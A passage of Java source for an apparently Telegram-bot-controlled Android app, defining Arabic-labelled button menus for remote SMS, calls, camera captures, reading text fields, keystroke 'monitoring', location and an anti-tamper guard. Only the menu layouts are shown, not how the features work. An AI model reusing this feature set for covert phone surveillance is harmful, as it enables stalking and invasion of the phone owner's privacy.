                row(rowBtn("🔙 القائمة الرئيسية", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    /** Feature 8: one tap per communications action. */
    public static JSONObject commsKeyboard() throws Exception {
        JSONArray kb = rows(
                row(rowBtn("📨 إرسال رسالة SMS", "cb_comms_sms"), rowBtn("📞 اتصال برقم", "cb_comms_call")),
                row(rowBtn("👤 جهة اتصال جديدة", "cb_comms_addcontact"), rowBtn("🚫 حظر رقم", "cb_comms_block")),
                row(rowBtn("✅ رفع الحظر", "cb_comms_unblock"), rowBtn("📋 الأرقام المحظورة", "cb_comms_blocked")),
                row(rowBtn("🎵 النغمات", "cb_comms_ringtone"), rowBtn("🔊 مستويات الصوت", "cb_comms_volume")),
                row(rowBtn("🔇 كتم الصوت", "cb_comms_mute"), rowBtn("🔊 رفع الصوت", "cb_comms_up"),
                        rowBtn("🔉 خفض الصوت", "cb_comms_down")),
                row(rowBtn("🔙 القائمة الرئيسية", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    /** Feature 12: the alert switches, each showing its own state. */
    public static JSONObject alertsKeyboard(android.content.Context c) throws Exception {
        boolean install = AppWatcher.installAlerts(c);
        boolean uninstall = AppWatcher.uninstallAlerts(c);
        Settings s = new Settings(c);
        JSONArray kb = rows(
                row(rowBtn((install ? "✅" : "⛔") + " تثبيت تطبيق جديد", install ? "cb_alerts_install_off" : "cb_alerts_install_on")),
                row(rowBtn((uninstall ? "✅" : "⛔") + " إزالة تطبيق", uninstall ? "cb_alerts_uninstall_off" : "cb_alerts_uninstall_on")),
                row(rowBtn((s.simAlertEnabled() ? "✅" : "⛔") + " تنبيه الشريحة",
                        s.simAlertEnabled() ? "cb_alerts_sim_off" : "cb_alerts_sim_on")),
                row(rowBtn((s.selfieOnWrong() ? "✅" : "⛔") + " صورة مع محاولة فتح القفل",
                        s.selfieOnWrong() ? "cb_alerts_selfie_off" : "cb_alerts_selfie_on")),
                row(rowBtn("🗂 آخر أحداث التطبيقات", "cb_app_events"),
                        rowBtn("🔄 تحديث", "cb_app_alerts")),
                row(rowBtn("🔙 القائمة الرئيسية", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    /** The whole Arabic command list as a keyboard of areas. */

    /* ------------------------- 1.70 advanced control ------------------------ */

    public static JSONObject accessKeyboard() throws Exception {
        JSONArray kb = rows(
                row(rowBtn("🔧 إصلاح تلقائي", "cb_access_fix"), rowBtn("⚙️ شاشة النظام", "cb_access_open")),
                row(rowBtn("🔄 تحديث التشخيص", "cb_access")),
                row(rowBtn("🔙 القائمة الرئيسية", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    public static JSONObject macroKeyboard() throws Exception {
        JSONArray kb = rows(
                row(rowBtn("➕ مثال جاهز", "cb_macro_demo")),
                row(rowBtn("🧩 قائمة الماكرو", "cb_macro")),
                row(rowBtn("🔙 القائمة الرئيسية", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    public static JSONObject installKeyboard(android.content.Context c) throws Exception {
        JSONArray kb = rows(
                row(rowBtn("🔓 السماح بالتثبيت", "cb_install_allow"), rowBtn("📦 الحالة", "cb_install_status")),
                row(rowBtn("🔙 القائمة الرئيسية", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    public static JSONObject kbdKeyboard() throws Exception {
        JSONArray kb = rows(
                row(rowBtn("🔄 تحديث الحقول", "cb_kbd"), rowBtn("📋 قراءة الحقل", "cb_kbd_copy")),
                row(rowBtn("🧹 مسح الحقل", "cb_kbd_clear"), rowBtn("⏎ Enter", "cb_kbd_enter")),
                row(rowBtn("🔙 القائمة الرئيسية", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    public static JSONObject guardKeyboard(android.content.Context c) throws Exception {
        boolean on = AntiTamper.isOn(c);
        JSONArray kb = rows(
                row(rowBtn("🔧 إصلاح فوري", "cb_guard_fix"), rowBtn("🗂 الأحداث", "cb_guard_events")),
                row(on ? rowBtn("⛔ إيقاف الحرس", "cb_guard_off") : rowBtn("✅ تشغيل الحرس", "cb_guard_on")),
                row(rowBtn("🔙 القائمة الرئيسية", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    public static JSONObject camWatchKeyboard() throws Exception {
        JSONArray kb = rows(
                row(rowBtn("📸 3 صور أمامية", "cb_camwatch_front"),
                        rowBtn("📷 3 صور خلفية", "cb_camwatch_back")),
                row(rowBtn("⏹ إيقاف", "cb_camwatch_off")),
                row(rowBtn("🔙 القائمة الرئيسية", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    public static JSONObject commandsKeyboard() throws Exception {
        JSONArray kb = rows(
                row(rowBtn("📱 الجهاز والتشخيص", "cb_sec_device"), rowBtn("📸 الكاميرا والوسائط", "cb_sec_media")),
                row(rowBtn("💾 البيانات", "cb_sec_data"), rowBtn("🗂 الملفات", "cb_sec_files")),
                row(rowBtn("📡 الاتصالات", "cb_sec_comms"), rowBtn("⚡ أدوات الهاتف", "cb_sec_tools")),
                row(rowBtn("🚨 التنبيهات", "cb_app_alerts"), rowBtn("🛡️ الأمان والحماية", "cb_security")),
                row(rowBtn("🎛 التحكم عن بعد", "cb_remote"), rowBtn("📍 الموقع", "cb_loc_panel")),
                row(rowBtn("🕵️ المراقبة", "cb_keys"), rowBtn("⏱ الجدولة", "cb_cron_list")),
                row(rowBtn("🆕 تحكم متقدم", "cb_sec_adv"), rowBtn("🔎 إمكانية الوصول", "cb_access")),
                row(rowBtn("🔙 القائمة الرئيسية", "cb_refresh_menu")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }

    public static JSONObject busyKeyboard(String taskName) throws Exception {
        JSONArray kb = rows(row(rowBtn("⏳ " + taskName + " - يرجى الانتظار...", "cb_busy")));
        JSONObject o = new JSONObject();
        o.put("inline_keyboard", kb);
        return o;
    }
}
